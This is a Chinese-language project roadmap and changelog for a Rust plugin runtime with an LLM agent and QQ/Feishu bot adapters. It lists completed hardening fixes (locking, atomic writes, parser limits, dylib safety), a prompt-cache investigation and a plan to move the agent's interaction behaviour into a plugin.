### 5.2.12 插件业务硬化（K 批，2026-07-17 已闭合）

- [x] **QQ system_notify 拒绝 bad group id**（P1-26）— `.parse().unwrap_or(0)` 换成 `parse::<i64>` + `id > 0` 校验；非法 id 跳过 + stderr 警告，不再静默发送到 group 0。
- [x] **QQ dedup FIFO**（P1-38）— `HashSet<String>` 换成 `VecDeque<String>`，`push_back` + `pop_front` 保证正确 FIFO 驱逐，"驱逐最旧" 不再是随机集合序。
- [x] **QQ 队列上限计数**（P1-39）— 新增 `MESSAGE_QUEUE_DROPPED: AtomicU64`，队列 >= 128 时递增；每 2^n 次到 stderr。之前静默丢弃。
- [x] **QQ WebSocket 死代码删除**（P1-40）— `start_ws_server` / `handle_ws_connection` (73 行) + `tungstenite` Cargo 依赖移除。
- [x] **Gacha node_id 白名单**（P1-43）— `GachaRequest` 加 `node_id` 字段；`gacha_status` 只允许 `cmd=status`，其他节点走原命令集。之前 agent 用 `gacha_status` 节点发 `cmd=reset` 就能清 pity。
- [x] **Expr parser 深度限制**（P1-45）— `Parser` 加 `depth` 计数器 + `MAX_PARSE_DEPTH=512` + 每个 parse_* 方法 `enter_scope`/`exit_scope` 包裹。`1^1^1^...` 与深嵌套括号不再栈溢出，返回 `TooDeep`。
- [x] **Expr factorial 上限**（P1-46）— 输入 > 170 直接返回 `FactorialOverflow`；`10000000000!` 之类的 CPU DoS 不再可行。
- [x] **Expr NonFinite 显式错**（P1-47）— `Pow` 结果非 finite 返回 `EvalError::NonFinite`；`10^500`、`(-1)^0.5` 不再触发 serde_json NaN 序列化崩溃。
- [x] **graph_registry 多 producer 确定性 + 显式诊断**（P1-50）— `candidates.sort()` 保证选择跨构建一致；诊断信息改为 `candidates=[...] chosen=X (sort-stable)` 便于 kernel status 与 HTML render 上报。

未做（在 K 剩余项，非紧急）:
- P1-41 shell cwd escape / P1-42 shell script quote / P1-44 gacha lock+atomic /
  P1-48 package.rs generated docs / P1-49 normalize_crate_name conflict /
  P1-51 cycle topo_level=0 / P1-52 main.rs sessions eviction /
  P1-53 main.rs message misrouting.

### 5.2.11 Agent 层硬化（J 批，2026-07-17 已闭合）

- [x] **`fs_search` 早停**（P1-27）— 新增 `walk_code_files_ctl` + `WalkControl::Stop`；`agent_search_code` 命中 40 后立即中止目录遍历，不再继续读文件 / 触发 IO。
- [x] **`agent_read_file` 加 byte cap**（P1-28）— 读盘前 `metadata().len()` 检查，超过 16 MiB 直接拒；即使 sandbox 允许 `/dev/zero` 之外的大文件也不会 OOM。
- [x] **`agent_replace_in_file` 拒绝多重匹配**（P1-29）— 命中数 !=1 报错（0 = pattern not found；>1 = 需要更多上下文）。旧行为 `replacen(..., 1)` 会静默改错位置。
- [x] **`agent_rename_file` 备份 destination**（P1-30）— rename 前若 `new_path` 已存在，先把它的字节备份进 rollback；`revert_changes` 现在能还原被覆盖的目标。
- [x] **`compact_history` 重算 estimated_tokens**（P1-32）— compact 后重新从 `history` 汇总，不再"只增不减"。之前 400K→800K 触发一次 compact 后每次请求都触发，且 compact early-exit no-op，导致 guard 永久失效。
- [x] **`compact_history` UTF-8 char/byte 一致**（P1-33）— `content.len() > 500`（byte）改成 `content.chars().count() > 500`（char），中文/多字节文本的 `…` 标记不再一致触发。返回值改为 `(old_len, new_len)` 供 tool 使用。
- [x] **`send_chat_request` 4xx 不重试**（P1-35）— 400-499（除 408 / 429）直接返回 `LlmRequestFailed`，不再对坏 API key / bad model / 权限拒绝重试 3 次。
- [ ] **Session self-lookup 冲突**（P1-25）— 需要把 session 存 `Arc<Mutex<...>>` 共享，大重构，未做。当前 `agent_compact_context` 在 turn 内仍返回 AgentSessionNotFound。
- [ ] **P1-26 QQ group id .parse().unwrap_or(0)** — 待 K 批。
- [ ] **P1-31 96-turn overflow / P1-34 streaming reader / P1-36 unknown_tool double / P1-37 timeout 联动** — agent 层深修，未做。

### 5.2.10 Reload / 生命周期硬化（I 批，2026-07-17 已闭合）

- [x] **`reload_subtree` stop 走 FFI 加 `catch_unwind`**（P1-19）— 每次 Task stop 调用被 `panic::catch_unwind(AssertUnwindSafe(...))` 包裹；插件 stop 处理器 panic 不再跨 C ABI unwind（UB）也不再让整个 reload 崩。panic message 落到 stderr。
- [x] **Phase-1 pre-loaded dylib 生命周期澄清**（P1-20）— 加显式注释：`_dylib` 是 struct-owned by-value handle，drop 于 fn return（Phase 2 之后）；invoke 路径每次自开 `LoadedDylibApi::open`，registry 不缓存函数指针，无 dangling reference。原 concern 事实上不构成 bug，但注释固化契约。
- [x] **`reload_subtree` 新 snapshot_id**（P1-21）— `to_snapshot_id` 使用 `make_snapshot_dir_name()` 生成新 id；invocation trace 现在能区分 reload 前后。
- [x] **`retired_snapshots` 加上限**（P1-22）— 除 Weak-dead 清理外，硬上限 `MAX_RETIRED_SNAPSHOTS = 64`，超出时按 FIFO 丢弃最旧的 `staged_artifact_root` + 目录；长活 agent session pin snapshot 也只能 leak 有限前缀。（2026-07-28 补：这条只覆盖 reload 时被退休的快照；跨 hash 目录的孤儿与 live snapshot 的回收见 5.2.37。）
- [x] **`plugin_history` 加 eviction**（P1-23）— hard cap `MAX_PLUGIN_HISTORY = 1024`；每次 `push_front` 后 `pop_back` 到上限内。之前 unbounded VecDeque 长运行会 OOM。
- [x] **Session 若干次要问题**（P1-24）— (a) 新 `delete_session_snapshot(session_id)` API，让 completed/reset 的 session 从磁盘摘除；(b) `detect_crash_and_recover` 用 `session.kind()` 决定 `AgentSessionKind`（`plugin_iteration` 走 PluginIteration 而不是硬编码 RuntimeShell）；(c) auto-save 的 tmp 文件名从共用 `.<id>.json.tmp` 换成 `.<id>.json.tmp.<seq>`（atomic 计数器），并发 `agent_send` 同一 session 不再互踩。

### 5.2.9 原子写入 / rollback（H 批，2026-07-17 已闭合）

- [x] **`write_shutdown_memory` 原子写**（P1-15）— 新 helper `atomic_write_bytes`（tmp + sync_all + rename）；crash 中留 truncated JSON 的问题消失。
- [x] **`create_plugin` workspace 清单加 flock**（P1-16）— `plugins/Cargo.toml.create-lock` 上 fcntl LOCK_EX；两个并发 `create_plugin` 不再互相踩 members。写入本身走 `atomic_write_bytes`。
- [x] **`write_pretty_json` 通用 durable 写入**（P1-17）— `write_pretty_json`（docs interfaces.json / artifact index.json 的写盘入口）改成 tmp + sync_all + rename。`refresh_artifact_index` / `prepare_artifacts_locked` 转用它。lock file 也补了 `sync_all`。
- [x] **`kernel/auto_update.rs::execute` 全路径 rollback**（P1-18）— 逐 patch 应用改成 `apply_one` 闭包 + Err 分支主动 `self.rollback(&backups)`；任何一 patch 失败都会把已经写完的前几个 patch 全部还原，不再半途留下工作树脏。

### 5.2.8 Lock / 生命周期硬化（G 批，2026-07-17 已闭合）

- [x] **`record_plugin_iteration_outcome` 单锁段**（P1-9）— 拆成"每个 Mutex 单独作用域"，函数在任意瞬间最多持有一把锁；与 `select_issue_for_request` 等 `plugin_issues → plugin_history` 反向路径不再冲突。文件内 canonical lock order 也补了注释。
- [x] **`kernel::notify::register` 去重 + `unregister`**（P1-10）— 已注册的 `(plugin_path, node_id)` 重复 register 是 no-op；reload 时可用 `unregister` / `unregister_plugin` 移除。之前 push-only 让 reload 累积重复交付。
- [x] **`kernel::health::start_health_loop` 支持停止**（P1-11）— 返回 `HealthLoopHandle`（内含 `AtomicBool` + `JoinHandle`）；`Drop` 或 `stop()` 都会 set flag + join 线程。sleep 拆成 500ms 分片，shutdown 延迟 ≤ 500ms。runtime-only 分支目前用 `mem::forget` 保留原语义，等 shutdown-orchestration 换成显式 stop。
- [x] **`static mut AGENT_TRIGGER_TX` → `OnceLock<Sender>`**（P1-12）— 无 unsafe 的初始化-一次 + 并发安全 read。
- [x] **`libc::signal(SIGTERM)` → `sigaction`**（P1-19/12）— 用 POSIX `sigaction(2)` + `SA_RESTART` 装 SIGTERM→SIGINT forwarder；老 `signal(2)` 在多线程进程下语义不定，现在显式定义。
- [x] **`PluginRegistry` 8 处 `.expect(...)` → tolerant lock**（P1-13）— 全部换成 `.unwrap_or_else(|poison| poison.into_inner())`，与 `context/mod.rs` / `kernel/notify.rs` 保持一致。任何加载路径 panic 中毒后，registry 不再让每一个 reader 都 crash。
- [x] **`TASK_LIBRARIES` 已随 P0-16 修**（P1-14）— tolerant lock，不再 `unwrap`。

### 5.2.7 并行执行引擎硬化（F 批，2026-07-17 已闭合）

- [x] **`commit_session` CAS**（P1-1）— `session_version` 用 `compare_exchange` 单步领取版本；两个线程并发 commit 同一 expected_version 不再都通过检查后各自 `fetch_add`。冲突方走 `CommitConflict` 错误。
- [x] **`list_by_ns` 与 `lookup_slot_entry` 锁序统一**（P1-2）— 都改成 active → overlays → request → session → global；`list_by_ns` 先 clone overlay snapshot 再顺序拿其它 lock，两条路径反向锁序造成的双工死锁被消除。
- [x] **并行路径 Router skip 语义对称**（P1-3）— skip 计算移到 Router 判定之前；`skip: skip` 不再叠加 `router_run.is_none()`，Router 现在遵守单线程一致的 AllOf-skip 规则。
- [x] **并行 batch 保留 priority 排序**（P1-4）— `BTreeMap<CorrelationKey, ReadyItem>` 去重后先 `sort_by(cmp_ready)`（topo_level → priority → ids）再 `take(N)`；高优先级 transition 不再因 correlation-key 字典序被低优先级挤掉。
- [x] **并行 runner panic 不再毒化 executor**（P1-5）— `h.join()` 的 `Err(panic)` 被翻译成 `RuntimeError::Invariant`（附 panic message），本 batch 其它 job 的结果仍能被 merge。之前 `.unwrap()` 让整个 executor 崩掉。
- [x] **`KeyedPair` arity 校验**（P1-6）— `execute_net` 入口对所有 KeyedPair transition 校验 input arc 数是否恰好 2；1 或 ≥3 直接 `RuntimeError::Invariant`，不再"静默永不 fire"。
- [x] **Router Timeout 不再覆盖 Success**（P1-7）— `execute_router` 仅当 `raw_outcome != Success` 且超时时才把结果改成 Timeout；慢成功保留 Success 不再被回滚。
- [x] **`eval_first_success` 不再永远 Wait**（P1-8）— completion counter 改用 `outcomes.iter().all(...)` 直接从状态源判定，某个 upstream 已 terminal 但未入 `completion_order` 时也能正确 CompleteFailure。

### 5.2.6 Build / Load 硬化（第 2 批，2026-07-17 已闭合）

- [x] **`invoke_dylib` UAF**（P0-11）— `CatalogPlugin` 现在持有 `Arc<Mutex<Option<LoadedDylib>>>`。首次 invoke 时 dlopen 并缓存 `Library` + `api_ptr`；后续 invoke 直接复用。返回的 `PluginResponse.payload` 内存所属的 dylib 与 `CatalogPlugin` 同生命周期，不再存在 dlclose-after-return 的悬空 String 问题。
- [x] **ABI fingerprint 校验**（P0-12）— `ArtifactIndexEntry` 新加 `abi_fingerprint` 字段（可选，兼容老 index）；host 首次加载 dylib 时调用 `(api.abi_fingerprint)()` 并与 index 记录比对，不匹配返回 `PluginHostError::AbiFingerprintMismatch` 拒绝 invoke。之前该字段完全是死代码。
- [x] **Loader docs-drift TOCTOU**（P0-14）— 每处 tmp 文件从共用 `<file>.tmp` 换成 `<file>.cordis-tmp.<pid>-<seq>-<nanos>` (`unique_staging_path`)，两个并发 loader 不再互相 clobber。整个 auto-heal 段用 fcntl `flock(LOCK_EX)` 拿排他锁 (`<snapshot_root>/artifacts/index.json.heal-lock`) 保护，跨进程互斥。

### 5.2.3 Build / Load 硬化（第 1 批，2026-07-17 已闭合）

- [x] **平台原生 dylib 后缀**（P0-9）— `rebuild_plugin_workspace` 用 `std::env::consts::{DLL_PREFIX, DLL_SUFFIX}` 而非硬编码 `.so`，macOS/Windows 上的 iteration 现在能跑。同时 `.so` 覆盖走新的 `stage_then_rename_file` helper：tmp + sync_all + rename，避免 live-mmap SIGSEGV。
- [x] **`materialize_artifact_entry` 同款硬化**（P0-8 补丁）— 也走 `stage_then_rename_file`，同一模板 stage-swap；共同解决过去两条 rebuild 路径的行为不一致。
- [x] **`lock_pid_is_live` 跨平台**（P0-10）— 从 `Path::new("/proc").join(pid).exists()` 改为 `libc::kill(pid, 0)` + errno 判定 (`ESRCH` = dead, `EPERM` = alive)。macOS/BSD 上不再把所有活锁误判为死锁。
- [x] **Loader sha256 校验**（P0-13）— `Loader::load_with_staging_root` 现在对每个 artifact 调用 `sha256_file` 并与 index 记录比对，不匹配就走 `PluginUnavailableReason::HashMismatch`（此前始终不校验，`HashMismatch` variant 是死代码）。
- [x] **`stage_file` 原子化**（P0-15）— 从 `remove + hard_link/copy` 双步改为 `stage <target>.cordis-staging.<pid>` + `rename`，两个并发 loader 不再互相 clobber 目标文件。
- [x] **`TASK_LIBRARIES` 从 `Vec` 换 `HashMap<plugin_path, ...>`**（P0-16）— 重复 invoke 同一 Task 节点不再累积 dylib mapping；reload 路径新增 `unregister_task_library` 让旧 `.so` 能被 OS 卸载。`.lock().unwrap()` 也换成 tolerant lock，poison 不再让 invoke 热路径直接 crash。

### 5.2.2 Rollback / Journal 硬化（2026-07-17 已闭合）

- [x] **写入前先备份**（P0-5）— `PluginEditExecutor::execute` 现在先把 `AppliedEditBackup` 推入 rollback，再调用 `atomic_write`；写入失败时本函数内立即 `rollback.rollback()` 并把错误上抛，工作树无残留。
- [x] **Rollback journal 持久化**（P0-6）— `persist_journal` 走 `<path>.cordis-tmp` + `sync_all` + rename；`RuntimeHost::boot` 在初始 snapshot 构建后自动调 `restore_plugin_iteration_workspace` 扫描 `plugin-iteration-edit-journal.json`，重放尚未清理的 rollback。
- [x] **Restore 幂等**（P0-7）— journal 头新增 `rollback_generation_id`；成功 restore 后写 sibling `.applied` marker（同样 atomic）。下次 boot 若 journal 与 marker 的 generation id 一致，跳过重放，避免二次 rollback 已恢复的源码。
- [x] **Artifact 参与 rollback**（P0-8）— `iterate_plugins` 在 `rebuild_plugin_workspace` 之前把即将被覆盖的 `artifacts/{plugin}.so` 备份进 rollback，并 re-persist journal。发生 rollback 时源码与编译产物一并回退，避免"source 回退但新 `.so` 留在盘上"的行为漂移。

### 5.3 工作流运行时适配层

- [ ] 实现 `WorkflowRuntime` trait，桥接到 `execute_net`、Router、Context 系统
- [ ] 实现 `EventSpec` 所需的运行时事件总线
- [ ] 实现 `AskUserSpec` 的人工审批回调机制

### 5.4 真实 canary 发布（流量分层 + 自动晋升）

当前已有：
- `run_plugin_canary()` — 基于 invocation sample 回放的单次 canary 检查
- promote/rollback 判定
- 回退安全网

尚未完成（TODO）：
- 流量分层（x% 流量走 candidate）
- 自动晋升（连续 N 次 canary pass → auto promote）
- 真实环境验证

### 5.5 Agent 工具面扩展

> 2026-06-05 更新：Web 搜索/抓取 + Git 操作已从 Kernel 拆为独立插件
> (`fixtures/plugins/web/` 和 `fixtures/plugins/git/`)，符合 Kernel 提供机制、Plugin 提供能力的原则。

当前 agent 有 15 个工具（read/write/search/run/revert/runtime ops），Kernel 自省 6 个，其余能力通过插件提供：
- [x] Web fetch / search — `web` 插件 (`web_search` 支持 Brave + Bing 双后端自动切换, `web_fetch` 节点；`web_fetch` 支持 `readable` / `raw` 两种模式，`raw: true` 返回未处理的 HTML 源码，用于提取 `<img src>` 图片地址)
- [x] Git 操作 — `git` 插件 (`git_diff`, `git_log`, `git_status`, `git_commit` 节点)
- [ ] 多文件 diff 预览（改动前展示将要修改的内容）

### 5.6 更多插件封装形态

- [ ] `cdylib` — 跨版本稳定 ABI
- [ ] `WASM` — 第三方插件沙盒
- [ ] `external process` — 不可信插件隔离

### 5.6.1 覆盖率文件级豁免清理（2026-08-03 实测，待开工）

`coverage.yml` 的 `--ignore-filename-regex 'cordis-runtime/src/(main|agent)\.rs'`（5.2.48 后为 `'.*crates/cordis-(runtime|cli)/src/(main|agent)\.rs'`，因为 `main.rs` 随二进制搬到了 `cordis-cli`）声称理由是
"进程/网络边界"，但**实测该理由对绝大部分内容并不成立**——去掉排除后跑一次全量覆盖：

```
29564/31950 = 92.5321%，未覆盖 2386 行（agent.rs 1201 / main.rs 1185）
```

按性质分类后，真正的边界代码只占极小部分：

| 类别 | agent.rs | main.rs |
|---|---|---|
| 真·网络边界（reqwest / SSE） | 6 | 0 |
| 真·进程/信号/REPL（`process::exit`/`ctrlc`/`sigaction`） | 0 | 22 |
| stdout 打印 | 30 | 135 |
| 错误臂 | 57 | 42 |
| 花括号/空行 | 234 | 206 |
| **其它（普通可测逻辑）** | **874** | **780** |

`agent.rs` 最大的未覆盖块是 `agent_read_file` / `agent_run_command` / `agent_delete_file` /
`agent_list_directory` / `execute_agent_tool_call`，即 `AgentToolHost` 的 ~35 个工具方法体；
抽样内容是文件大小上限判断与 argv 分词这类纯逻辑，与网络无关。**整文件排除顺带免测了
1600+ 行普通逻辑，排除范围远超其自称理由。**

两个文件性质不同，工作量不可一概而论：
- **`agent.rs`**：基本是纯补测，可测性无障碍。
- **`main.rs`**：最大块是 `fn main`（75 行）与 `run_llm_auto_update` / `run_auto_update` /
  `run_execute` 等 CLI 入口，要覆盖需把 argv 分发抽成可测函数——是**重构**而非补测；
  另有 `serve_usage` 34 行纯字符串，以及 22 行确实碰不到的 `process::exit`/信号安装。

**为什么单独成批**：与 LLM 拆分批（正在移动 `agent.rs` 内容）同时进行会制造冲突，且
混合后的 PR（1600 行补测 + 架构重构）无法有效 review。待 LLM 拆分落地、`agent.rs`
体量稳定后再开。

### 5.7 服务边界稳定化

- [ ] `DocRegistry` 升级为 HTTP/dedicated 服务
- [ ] `GraphRegistry` net 推导规则增强
- [ ] Agent 对话的 HTTP/WebSocket 远程接入

### 5.8 QQ adapter 接入真实 NoneBot 协议

- [x] WebSocket 事件接收（5.2.36 移植 `qq_ws_serve` Task 节点：tungstenite WS 服务器接收线上 Napcat ws 端口的 OneBot v11 事件；出站仍走 HTTP API）
- [x] 事件订阅 / 常驻运行（`qq_ws_serve` 作为 `NodeType::Task` 长驻，start/stop 生命周期 + 优雅停机）
- [ ] 出站也走 WS（当前出站仍是 HTTP client）

### 5.9 每个新消息的首轮 prompt-cache miss（2027-01-01 发现，2027-01-02 线上复核闭合）

- [x] **定位**：抓三条 Chat Completions 请求体 diff，system prompt（32,347 字符）、
  `tools`（26 个）和 `messages[0..2762]` 全部逐字节相同，唯一变化是最后一条
  `role:user` 的当前 batch；静默轮不写 history，history 条数一直是 2764。生产新消息
  只命中 `cached=13,330`（system/tools），同回合 follow-up 的 `cached=236,346` 是
  自动扩展缓存。
- [x] **Chat Completions 复核**：`cache_control` 不是 GPT-6 Astra 的字段；即使换用
  `prompt_cache_options` + `prompt_cache_breakpoint`、system/developer role、稳定
  `prompt_cache_key`，在全新唯一 history 上等待 10/60 秒，Chat Completions 仍只命中
  system/tools（13,330 / 无 tools 时 11,141），约 19k 的 history 不命中。此前看到的
  命中是复用了更早同内容请求留下的 cache entry。
- [x] **Codex/Responses 验证**：注册的 GPT-6 Astra 规则要求 `/v1/responses` + leading
  `developer` input item + `prompt_cache_options: {"mode":"explicit","ttl":"30m"}` +
  最后一条历史 user 的 `prompt_cache_breakpoint` + 稳定 `prompt_cache_key`。实测
  100 对/19,427 input tokens 的 call2 `cached=19,317`；生产 2,762 条历史/231,098 input
  tokens 的 call2 `cached=230,854`。当时的 production provider 仍走 Chat Completions，
  所以拿不到这个 cache。
- [x] **修复**：`llm_openai` 已增加 Responses transport：`wire_api`/传输 adoption、
  模型 gate（gpt-6/gpt-5.6+ 才走 Responses，DeepSeek 仍 Chat）、leading developer、
  `input_text`/`output_text`/`input_image`、扁平 tools、`function_call` /
  `function_call_output`、最后一条历史 user 的 `prompt_cache_breakpoint`、
  `prompt_cache_options`、来自 session id 的 `prompt_cache_key`、Responses SSE/usage
  解析；kernel 的 Chat `cache_control` marker 已移除。新增 SDK/config/agent/provider
  测试（provider mock SSE 覆盖文本、工具、DeepSeek fallback、cache breakpoint）。
  workspace/agent/runtime 单测与 clippy 通过（一次 `agent_tools` 测试在并行负载下
  报 Broken pipe，单跑和全套 runtime/agent lib 重跑均通过）。线上 `wire_api: responses`
  + `prompt_cache_control: true` 已写入并重启。
- [x] **上线抽测**：用新二进制直接 invoke provider，30 条真实历史 + 26 tools：
  call1 `endpoint=/v1/responses prompt=19,764 cached=0 write=19,520`，call2 同前缀
  `cached=19,520 write=0`。
- [x] **线上复核**（2027-01-02）：群 `975594881` 00:28:48 第一条新消息
  `endpoint=/v1/responses prompt=233,265 cached=0 write=228,086`；00:29:16 同群第二条
  （带图）消息 `prompt=235,993 cached=228,086 write=0`。会话快照
  `wire_api: responses / prompt_cache_control: true` 已落盘；重启后 5 次 GPT-6 请求
  全部走 `/v1/responses`，没有 provider 错误；三条服务 healthy。这两轮 bot 都以
  suspend 结束，群里没有可见回复，是模型/策略选择而非传输失败。

### 5.10 交互层插件化（长期方案；2027-01-02 开始）

目标：把会变的交互策略从 kernel 拆到可迭代的 `agent_behavior` 插件；
kernel 只保留安全/权限、工具执行、回合循环、会话和 provider 传输。模型通过
现有 PluginIteration 改 behavior 插件，不改 kernel。

- [x] **M1 接缝**：新增 `agent_behavior` 插件与 `agent_behavior` 能力节点；
  `AgentToolHost::agent_behavior_prompt` + `RuntimeHost::behavior_prompt` 固定插件
  路径调用；agent backend 把 persona/conduct/failure record/plugin hints 的拼接交给
  插件，插件缺失、报错或返回非法 payload 时回退到 kernel 内置 suffix。kernel 的
  base prompt、身份/安全规则、工具清单和回合循环未动。
- [x] **M1 行为等价**：内置 suffix 与插件 suffix 共用 M1 golden hash
  `2_767_606_394_011_989_418`；插件单测覆盖 persona/conduct/failure/hints 组合和
  非法请求；host 用 shared host 实际加载 `agent_behavior` 验证；新增
  `agent_behavior` 测试和接口文档。`agent_behavior` 的 `docs/agent/interfaces.json`
  由工件构建生成。
- [x] **M2 审计 + 显式语义**：审计确认 `selfcheck` 已跳过所有带 `tools` 的 assistant
  回合（包括只调 `suspend` 的回合），`NoToolCall` 只覆盖“写了正文但没调工具”的
  回合；CLI 的 no-outbound-send 日志不是失败统计。因此模型控诉的“主动沉默被算作
  失败”不成立，本次不新增分类器。新增 suspend-only selfcheck 回归测试。behavior
  插件新增 `--- Outcome semantics ---`：`suspend` 且无 outbound send 是合法静默，
  text-only 无工具才是 `no_tool_call`；插件 golden 单独更新，kernel fallback 仍
  固定 M1。CLI 日志改为 `turn ended without an outbound send → silent`，避免把
  静默和失败统计混在一起读。
- [x] **M3a QQ 终端发送**：behavior 插件按 session id 为 `qq:` 会话声明
  `terminal_actions`（`invoke_plugin/qq/qq_send`）；host 解析、agent backend 透传，
  agent loop 在**成功投递**的终端动作后直接收尾，不再要求 `suspend` / 多一轮请求。失败
  投递不结束，继续现有 nudge/重试路径。新增 host parser/shared-host 测试、agent
  terminal-action 匹配/成功/失败测试；outcome semantics 增加“终端发送由 runtime
  收尾，不要再调 suspend”的说明。Feishu 和“进度消息不算终结”的独立 respond 协议
  仍未做，见 M3b。
- [x] **M3b 原生 respond + Feishu 终结**：新增 kernel 原生 `respond` 工具，按
  session id（`qq:` / `feishu:chat:` / `feishu:user:`）路由到对应渠道 send node，
  成功后由 terminal action 收尾；`respond` 是 QQ/Feishu 的最终回复入口，Feishu 的
  `feishu_send` 保留为进度/额外消息。behavior prompt 说明终端回复由 runtime 收尾，
  CLI outbox/history 识别 respond。QQ 旧的 `qq_send` terminal 仍保留兼容；把 QQ
  也完全迁到 respond/进度分离留给 M3c。新增 route/execute/terminal/CLI 测试。
- [x] **M4a 节点目录按需**：`agent_behavior` 在 `qq:`/`feishu:` 会话里不再把 host
  的首段全量 node catalog 灌进 suffix，改为一段 `Node discovery` 提示（需要节点
  schema 时调 `get_kernel_status`/`list_nodes`）；shell 会话仍保留目录。单元测试覆盖
  渠道省略、渠道 hints 保留和 shell 保留。原生 26 个工具和 QQ/Feishu 的
  turn-contract 大段提示仍在，M4b 继续。
- [x] **M4b 渠道 hints 按来源隔离**：`AgentToolHost::agent_plugin_hint_entries` 把
  每个 system_hint 与 plugin path 配对；behavior 插件在 `qq:`/`feishu:` 会话里用
  结构化 entries，只丢掉另一个 channel 的 hint，保留非 channel 插件 hints 和当前
  channel hint；raw fallback 仍去掉 catalog。新增 host shared-entry 测试和插件
  QQ/Feishu/其他插件 hints 测试。
- [x] **M4c 原生工具 allowlist**：behavior 插件为 `qq:`/`feishu:` 返回
  `exposed_tools`（保留 invoke_plugin/respond/读写/自检/迭代等 19 项）；kernel 的
  `tool_specs` 只暴露这些，`suspend` 仍由回合协议追加。宿主把 prompt suffix、
  terminal actions、exposed tools 合成一个 `agent_behavior_plan`，agent backend 每
  回合一取一缓存。基座提示删掉过时的静态 "YOUR TOOLS" 清单，改为以本次 tool
  interface 为准，并把“只调 suspend 才结束 / 调 qq_send 回复”改成终端回复/静默
  语义。新增 allowlist/plan/shared-host 测试。
- [x] **M5a 渠道规则/历史案例按需检索**：有结构化 entries 时，behavior 插件
  从常驻后缀里移除当前渠道（以及另一个渠道）的完整 system_hint，只留紧凑的
  respond/suspend/send 核心约定和 `recall_channel` 指针；新 kernel 工具
  `recall_channel` 按 session 前缀返回当前渠道完整规则/历史案例。非渠道插件
  hints 继续常驻；无 entries 的旧宿主保留 raw fallback。新增 recall 选择、工具
  执行、插件按需 note 与 allowlist 测试。
- [x] **M5b 人格长历史按需检索 / 群记忆确认**：persona 超过 4000 字符时只保留
  预览并指向新 kernel 工具 `recall_persona`（返回完整 soul overlay）；短人格
  原样常驻。QQ 群记忆本来就是 pointer-only、按需用 `qq_get_group_memory` 读取，
  这次补确认。新增长/短人格 suffix、recall 工具和 allowlist 测试。M5 完成。

现状：模型现在可以 `request_iteration` 修改 `agent_behavior` 插件（插件目录内，
走快照/回滚），kernel 仍只读。生产仍跑 main 的 M1（2027-01-02 11:22 重启，三条
服务 healthy）；M2-M5 只在 stacked PR 中，未合并、未部署；`agent_behavior` 工件
仍在 artifacts。

## 6. 建议优先级

1. **闭合执行引擎缺口** — `gate.rs` 接入或清理、`ArcSpec.required` 强制执行、`KeyedPair`/`KeyedGroup` 真正的键控匹配。这些是设计文档承诺但未生效的核心语义。
2. 把 Service auto-start 接入 plugin load，让 Task 节点能随插件自动启停。
3. 扩展 Agent 工具面（web fetch、git），提升自主能力。
4. 实现工作流运行时适配层，让 SDK 端已就绪的类型系统在运行时可用。
5. 补更多插件样例与契约测试，验证 loader 边界。
6. 在契约稳定后考虑扩展到 `cdylib` / `WASM`。

## 7. 当前最准确的总体判断

截至 2026-06-04：

- 架构主干和契约已经做完了。
- 自迭代已从固定管道升级为 Agent Loop，具备真实的读-写-构建-测试能力。
- 交互式 serve REPL 已完备（流式对话、readline、draft 安全）。
- Service 生命周期基础已完成，待接入 plugin load。
- **执行引擎"库完备，语义有缺口"** — `gate.rs`（248 行）、`scheduler.rs` 的 `run_deterministic`、`ActorExecutor` 是已实现但未接入的死代码；`ArcSpec.required`、`KeyedPair`/`KeyedGroup`、`NodeType::Gate`、`Terminal` 结束语义是已定义但未生效的语义。
- **工作流 SDK 已就绪，运行时适配层缺失** — `WorkflowRuntime` trait 与 6 种原语在 SDK 中有定义和测试，但运行时桥接层尚未实现。
- **金丝雀发布只有单次回放，无流量分层和自动晋升。**
- 未完成的主要是：执行语义闭合、产品化、服务化、更多插件形态和金丝雀闭环。

### 4.6 一次性 `invoke` CLI 不注入 `settings`

`settings` 的注入点在 `RuntimeSnapshot::invoke`（`RuntimeHost` 路径：agent 工具、console/REPL、
`execute_target`）。调试用的 `cordis-runtime invoke <plugin> <node>` 走 `PluginInvoker`，它只加载
插件、不读 `config/plugins/`，所以同一个 `filesystem` 插件在调试 CLI 里只认 fixtures 根，对配置
出来的目录会报 `access denied`。补齐方式是让 `PluginInvoker::load` 也加载 `RuntimeConfig` 并同样
注入，属独立小批。

### 4.7 `runtime.snapshot_root` / `kernel.change_history_limit` 不支持热重载

前者决定 staging 根，进程内已固定；后者在 `RuntimeKernel::new` 时写进 `ChangeMemory`。两者在
reload 时保留 boot 值（`snapshot_root` 会打日志说明），要改只能重启。若要支持，需要定义
"换 staging 根时旧快照与 retired 目录怎么回收"的语义。


### 4.9 ~~agent 没有迭代批准通道~~（2026-10-29 已闭合，见 3.24）

